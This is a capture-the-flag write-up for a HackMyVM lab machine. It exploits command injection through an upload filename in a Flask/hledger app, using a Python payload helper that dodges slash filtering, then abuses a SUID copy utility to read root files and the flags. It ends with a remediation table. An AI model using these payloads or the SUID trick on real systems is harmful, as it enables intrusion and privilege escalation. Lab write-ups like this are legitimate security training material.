# Ledger Write-up

| Field | Value |
| --- | --- |
| Platform | HackMyVM |
| Machine | Ledger |
| Difficulty | Easy |
| Services | `22/tcp` OpenSSH 10.0p2 Debian 13, `5000/tcp` Werkzeug 3.1.8 + Python 3.13.5 (hledger 1.32.3) |
| Vulnerability | Command injection in the upload filename (CWE-78), path traversal on save (CWE-22), and a SUID copy utility at `/usr/local/bin/ledger-archiver` (CWE-269, CWE-732), no CVE |
| Date | 2026-12-02 |

Port 5000 runs a Flask app called SimpleLedger that wraps the `hledger 1.32.3` accounting CLI. The page has two forms: a CSV upload and a balance report. The filename from the upload form is inserted verbatim into a command string run with `subprocess.run(..., shell=True)`, so a single `;` in the filename is enough to run commands as `www-data`. The report route does not share the flaw because it uses an argument list and a regex.

From `www-data`, `/etc/passwd` shows a user named `finance` with a `700` home. The journal, the rules file, and the crontab hold no password. The way to root comes from `/usr/local/bin/ledger-archiver`, a SUID binary that copies a source file to a destination without checking either path. That binary copies `user.txt` and `/root/root.txt` as root.

This path uses no CVE. Both weaknesses are ordinary mistakes: a command string assembled from user input, and a SUID bit left on a copy utility.

```mermaid
flowchart LR
    A["5000/tcp<br/>Flask + hledger 1.32.3"] -->|"filename into shell=True"| B["RCE www-data"]
    B -->|"cat /etc/passwd"| C["finance, home 700"]
    B -->|"SUID copy utility"| D["/usr/local/bin/ledger-archiver"]
    D -->|"copy as root"| E["user.txt + root.txt"]
```

## 1. Recon

The first scan only looks for live hosts on the local network, so it checks the port most likely to be open:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ sudo nmap -Pn -n -p22 --open 192.168.1.0/24
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-02 11:03 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0012s latency).

PORT   STATE SERVICE
22/tcp open  ssh

Nmap done: 256 IP addresses (256 hosts up) scanned in 2.47 seconds
```

Every flag does its own job. `-Pn` skips host discovery, so nmap still checks hosts that do not answer ping. Because every address is treated as up, the real signal is port 22 being open. `-n` skips DNS lookups so the sweep of 256 addresses stays quick. `-p22` checks only port 22, and `--open` hides closed ports to keep the output short. `192.168.1.0/24` is the 256-address subnet.

This scan only proves that `192.168.1.7` is alive. Other ports are still invisible, and scanning all of them with `-p-` is the safer habit. On this box, port 5000 only appears in the next scan.

Service scan on the host that answered:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ nmap -sC -sV -T4 192.168.1.7
Starting Nmap 7.98 ( https://nmap.org ) at 2026-12-02 11:02 +0700
Nmap scan report for 192.168.1.7
Host is up (0.0053s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
5000/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)
|_http-title: SimpleLedger \xE2\x80\x94 Internal Accounting
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

`-sC` runs the default NSE scripts, here `http-title` and `http-server-header`. `-sV` guesses service versions, and `-T4` raises scan speed for a local lab. `Werkzeug/3.1.8` is the Flask development server, not nginx or Apache. Apps like this are usually small, with one or two routes, so the page is worth more than directory brute force.

Port 22 is useless without credentials, so port 5000 is the entry point.

## 2. Web recon

Fetch the page with its headers:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -i http://192.168.1.7:5000/
HTTP/1.1 200 OK
Server: Werkzeug/3.1.8 Python/3.13.5
Date: Wed, 02 Dec 2026 04:05:12 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 6457
Connection: close
```

`-i` prints headers and body. The headers worth reading are `Server` and `Set-Cookie`. There is no `Set-Cookie` here, so the app has no session and no login.

The 6457-byte body is too long for the terminal, so save it and search for the interesting parts:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s http://192.168.1.7:5000/ -o page.html
┌──(nothspec㉿Nothspec)-[~]
└─$ grep -nE '<form|action=|name=|<!--' page.html
```

`-s` silences the progress meter and `-o` writes the body to `page.html`. In `grep`, `-n` prints line numbers and `-E` enables regex, so several patterns can be joined with `|`. The relevant excerpt from the result:

```html
<!-- TODO: sanitize uploaded filename before passing it to the hledger import command -->
<form method="POST" action="/upload" enctype="multipart/form-data">
  <input type="file" name="csvfile" id="csvfile">
...
<form method="GET" action="/report">
  <input type="text" name="account" id="account" value="assets">
  <input type="text" name="filter" id="filter" placeholder="e.g. acct:bank">
```

That TODO comment says two things at once: the upload filename is used in the `hledger import` command, and nothing sanitizes it. A filename we send is likely part of the command line. The footer also names `hledger 1.32.3`, so the program behind the form is known before we get a shell.

<img src="image.png" alt="SimpleLedger page at 192.168.1.7:5000 with the Import transactions and Generate report forms" width="100%">

Before attacking, record how the report route behaves normally:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -sG "http://192.168.1.7:5000/report" --data-urlencode "account=assets" --data-urlencode "filter=acct:bank" | sed -n '/<pre>/,/<\/pre>/p'
      <pre>            -1000.00  assets:bank
--------------------
            -1000.00
</pre>
```

`-G` moves `--data-urlencode` values into a GET query string. `--data-urlencode` encodes the value correctly, for example `:` becomes `%3A`, and it is required so a payload is not mangled by the shell or by curl. The `|` sends the curl body to `sed`. `sed -n '/<pre>/,/<\/pre>/p'` uses an address range: from the line matching `/<pre>/` to the line matching `/<\/pre>/`, and `p` prints that range. `-n` turns off automatic printing, so only the output panel comes out instead of the whole stylesheet.

## 3. Injection through the filename

The upload form posts `multipart/form-data` to `/upload` with the field `csvfile`. In curl, `-F "csvfile=@ledger.csv"` sends that field, and `@` means the value is read from a file on disk:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ printf 'date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n' > ledger.csv
┌──(nothspec㉿Nothspec)-[~]
└─$ curl -s -F "csvfile=@ledger.csv" http://192.168.1.7:5000/upload | sed -n '/<pre>/,/<\/pre>/p'
      <pre>Imported: ledger.csv
   __   __       __
  / /  / /__ ___/ /__ ____ ____
 / _ \/ / -_) _  / _ `/ -_) __/
/_//_/_/\__/\_,_/\_, /\__/_/
                /___/
-------------------------------------------------------------------------------
hledger 1.32.3, linux-x86_64
Usage: hledger CMD [OPTS] [-- ADDONCMDOPTS]
...
```

`printf` prints a sample CSV, and `>` writes its output to `ledger.csv` instead of the screen. The response always starts with `Imported: <filename>`, then hledger output. With that argument order, hledger 1.32 never runs `import` and prints its command list instead. The flag for this case is `--rules-file`; with that one, hledger reads the rules and attempts the import. The page therefore looks normal even though the import never runs.

curl is awkward for payloads because `;` is its own field-option separator inside `-F`. Python `requests` sends the filename as-is:

```python
import requests

CSV = b"date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n"
requests.post("http://192.168.1.7:5000/upload",
              files={"csvfile": ("x.csv;id", CSV, "text/csv")})
```

In `files`, each field is a tuple `(name, content, type)`: `x.csv;id` is the name the server sees, `CSV` is the file content, and `text/csv` is the Content-Type. The CSV content is only filler. The app saves it, but hledger never reads it because the import never runs.

The tail:

```
... OTHER (hledger-* addon commands found in PATH)

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

"Tail" here means the last lines of the `<pre>` block, and the three dots at the start mark dozens of lines that were cut. The full response order is `Imported: x.csv;id`, then the hledger help dump, then the `uid` line. The reason is that the shell runs the `hledger` part first, then runs `id` after the `;`, and both write to the same stdout. If you only read the first lines, use `head`, or truncate the output, the `uid` line never shows up.

The cause of all this is in the app source, readable as `www-data`:

```python
save_path = os.path.join(UPLOAD_DIR, filename)
f.save(save_path)

cmd = f"hledger -f {JOURNAL} --rules {UPLOAD_DIR}/default.rules import {save_path} 2>&1"
result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
output = result.stdout + result.stderr
```

Four things matter in that snippet:

- `shell=True` with an f-string means the filename is part of a shell command, not data.
- `f.save(save_path)` runs before the command, so the file is written first.
- `timeout=5` limits every command. Anything slower is cut off, and the app returns `Command ... timed out`.
- `2>&1` at the end of the command merges hledger stderr into stdout, and the app adds `stdout` to `stderr`, so error messages show up too.

The first attempt in this session used `$(id).csv`, and it looked like a failure:

```
filename: $(id).csv
```

The file is saved under that literal name first. The shell then substitutes `$(id)` inside the path argument, so the `uid=...` text becomes part of the filename hledger looks for. The command does run, but its output is never printed. All you see is `Imported: $(id).csv` and an hledger failure. That is why the earlier example uses `;id`: the separator makes the second command stand alone instead of becoming part of the path.

Why a payload cannot contain `/`:

`f.save(save_path)` uses `os.path.join(UPLOAD_DIR, filename)`. If the payload contains `/`, that path points at a subdirectory that does not exist, `open()` fails, and the app returns HTTP 500. For example, `x.csv -f /etc/passwd` returns 500 before hledger ever runs. The fix is to avoid `/` in the filename and build it at runtime:

```bash
c=$(pwd|cut -c1)
```

The `|` sends the stdout of `pwd` into the stdin of `cut`. `pwd` returns `/var/www/simpleledger`, and `cut -c1` takes the first character, which is `/`. So `${c}etc${c}passwd` is `/etc/passwd`. The braces are required because the shell would read `$cetc` as one variable name.

The `1>hmv_out` part sends hledger stdout to a file in the app directory, which `www-data` can write. The `>` redirects stdout to a file, so the help dump does not cover our own output.

All of those tricks are packed into a small helper:

```python
# upload.py
import re, sys, requests

BASE = "http://192.168.1.7:5000"
CSV = b"date,description,amount,account\n2024-01-15,x,10.00,assets:bank\n"

def run(cmd, pre="c=$(pwd|cut -c1);"):
    payload = "x.csv 1>hmv_out;" + pre + cmd.replace("/", "${c}")
    r = requests.post(BASE + "/upload",
                      files={"csvfile": (payload, CSV, "text/csv")},
                      timeout=30)
    m = re.search(r"<pre>(.*?)</pre>", r.text, re.S)
    print(m.group(1) if m else r.text)

run(sys.argv[1])
```

The `payload` line builds the filename from several parts: `x.csv` so `f.save()` succeeds, `1>hmv_out` to drop hledger stdout, `;` to separate commands, `pre` to set up `c`, and `cmd.replace("/", "${c}")` so every `/` in the command is replaced by that variable. `files={"csvfile": (name, content, type)}` is the multipart form. `re.S` lets `.` match newlines, so the whole `<pre>` block is captured, and `timeout=30` on the client keeps the script from hanging.

The helper reads files:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'id;cat /etc/passwd'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
root:x:0:0:root:/root:/bin/bash
...
finance:x:1001:1001::/home/finance:/bin/bash
```

The `;` separates two commands in one payload. `cat` follows `id` on the same line. The result shows one regular user, `finance`, and the home is mode `700`, so it cannot be read yet:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'ls -la /home'
total 12
drwxr-xr-x  3 root    root    4096 Sep  1 09:23 .
drwxr-xr-x 18 root    root    4096 Sep  1 06:35 ..
drwx------  2 finance finance 4096 Sep  1 09:12 finance
```

The `/report` route is safe. Its source uses an argument list and a `fullmatch` regex:

```python
cmd = ["hledger", "-f", JOURNAL, "balance", account]
result = subprocess.run(cmd, shell=False, capture_output=True, text=True, timeout=5)
```

`shell=False` means `;`, `$()`, and backticks are not interpreted. The regex only accepts patterns such as `acct:bank` or `depth:2`, and rejects spaces, `/`, `;`, and `$`. A `filter=acct:x;id` attempt gets `Invalid query syntax`. So the injection path really is the upload form only.

## 4. Local enumeration

Before touching SUID, check the cheapest routes: credentials and sudo.

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'sudo -n -l 2>&1; ls -la /var/www/simpleledger/data'
sudo: a password is required
total 12
-rw-r--r-- 1 www-data www-data   299 Sep  1 07:13 company.journal
-rw-rw-r-- 1 www-data www-data     0 Sep  1 07:29 default.rules
-rw-r--r-- 1 www-data www-data     0 Dec  1 22:13 webshell.php
```

The `;` separates two commands in one payload. `sudo -n` means do not prompt for a password; if it asks anyway, the account has no passwordless sudo. `-l` lists the sudo rules. `2>&1` merges stderr into stdout, so the sudo refusal is captured and shows in `<pre>`. `ls -la` shows permissions, owner, size, and time. `default.rules` is empty, and `webshell.php` is empty too, so neither helps. `company.journal` only holds sample transactions with no credentials.

Next is the SUID list. The app cuts every command after five seconds, so `find /` can time out, and the search is aimed at the directories that usually hold binaries:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'find /usr/bin /usr/sbin /bin /sbin /usr/local -perm -4000 -type f 2>/dev/null'
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/mount
/usr/bin/chfn
/usr/bin/umount
/usr/bin/su
/usr/local/bin/ledger-archiver
```

`-perm -4000` selects the setuid bit, `-type f` skips directories, and `2>/dev/null` drops permission errors from directories we cannot read. Most of the list ships with Debian. Only `/usr/local/bin/ledger-archiver` stands out, because a custom binary in `/usr/local/bin` is rarely given SUID.

## 5. The SUID ledger-archiver

Identify the file first:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'ls -la /usr/local/bin/ledger-archiver; file /usr/local/bin/ledger-archiver'
-rwsr-xr-x 1 root root 16320 Sep  1 09:02 /usr/local/bin/ledger-archiver
/usr/local/bin/ledger-archiver: setuid ELF 64-bit LSB pie executable, x86-64, ... not stripped
```

The `;` runs two commands in order. `ls -la` shows permissions, owner, size, and time. The `s` in `-rwsr-xr-x` is the setuid bit. When it runs, the process uses effective uid root even though the caller is `www-data`. `file` reads magic bytes to guess the file type, and the result says `setuid`, `ELF 64-bit`, and `not stripped`. A binary that is not stripped keeps function names and strings, which makes it easier to read.

The file is not stripped, so its strings are still readable:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py 'strings -n 5 /usr/local/bin/ledger-archiver | head -20'
Usage: %s <source-file> <destination-file>
Archive a ledger file into the protected backup store.
open source
open destination
write
Archived %s -> %s
```

`strings -n 5` prints runs of at least five printable characters. The `|` sends the result to `head -20`, which prints the first 20 lines so the output stays short. The `Usage` line explains the interface: a source file and a destination file. `open source`, `open destination`, and `write` show the body only opens two files and copies the content.

The flag paths do not come from the binary. They come from the earlier enumeration: `/etc/passwd` gives `finance` a home at `/home/finance`, and the standard layout of `user.txt` in the user home and `root.txt` in `/root` was assumed, as in the other write-ups in this repo. A `cat /home/finance/user.txt` attempt as `www-data` returned `Permission denied`, so the content could not be read. The SUID binary opens that path with root rights, and the copy containing the flag confirms the assumption. If the path were wrong, `ledger-archiver` would fail to open the source and produce nothing.

There is no path validation. The source can be any file, and so can the destination. Because the binary runs as root, both are opened with root rights:

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py '/usr/local/bin/ledger-archiver /home/finance/user.txt /tmp/uf.txt; ls -la /tmp/uf.txt; cat /tmp/uf.txt'
Archived /home/finance/user.txt -> /tmp/uf.txt
-rw-r--r-- 1 root www-data 43 Dec  2 00:21 /tmp/uf.txt
HMV{user-8b04d5e3775d298e78455efc5ca404d5}
```

```bash
┌──(nothspec㉿Nothspec)-[~]
└─$ python3 upload.py '/usr/local/bin/ledger-archiver /root/root.txt /tmp/rf.txt; cat /tmp/rf.txt'
Archived /root/root.txt -> /tmp/rf.txt
HMV{root-9726255eec083aa56dc0449a21b33190}
```

The `;` separates three commands: copy, check the copy's permissions, then read it. The `user.txt` copy is `-rw-r--r--`, owned by root with group `www-data`, so `www-data` can read it. The same binary opens the destination with `write` as root, so the write side is just as dangerous; only the read side is used here.

To tidy up, the copies in `/tmp` are owned by root, so `www-data` cannot remove them. Remove them as root. Other temporary files from the helper (`hmv_out` and the payload files under `data/`) can be deleted through the same channel as `www-data`.

## 6. Flags

| Flag | Path | Note |
| --- | --- | --- |
| User | `/home/finance/user.txt` | the `finance` home is `700`, read through the SUID `ledger-archiver` |
| Root | `/root/root.txt` | root only, taken with the same binary |

## 7. What went wrong, and how to fix it

| # | Finding | Impact | Fix |
| --- | --- | --- | --- |
| 1 | Upload filename inserted into a command string with `shell=True` | Command execution as `www-data` | Run hledger with an argument list and `shell=False`; the server picks the saved name, not the client |
| 2 | `os.path.join(UPLOAD_DIR, filename)` with no validation | Arbitrary file write as `www-data`, and a `/` in the payload turns into a 500 | Use `secure_filename` and a random name, reject `/` and `..` |
| 3 | `/usr/local/bin/ledger-archiver` is SUID root with no path check | Read and write of root files | Clear the SUID bit. If it is needed, restrict the source and destination directories |
| 4 | No authentication on the console | Anyone on the network can use the upload and report forms | Add login and authorization before the import feature |
| 5 | Werkzeug development server exposed on port 5000 | Not a production server, and risky if debug is enabled | Run behind gunicorn or uwsgi with debug off |

The box comes down to one app line that builds a command from user input, plus one SUID bit left on a copy utility. Neither has a CVE number, and both are preventable with an argument list and a SUID audit.
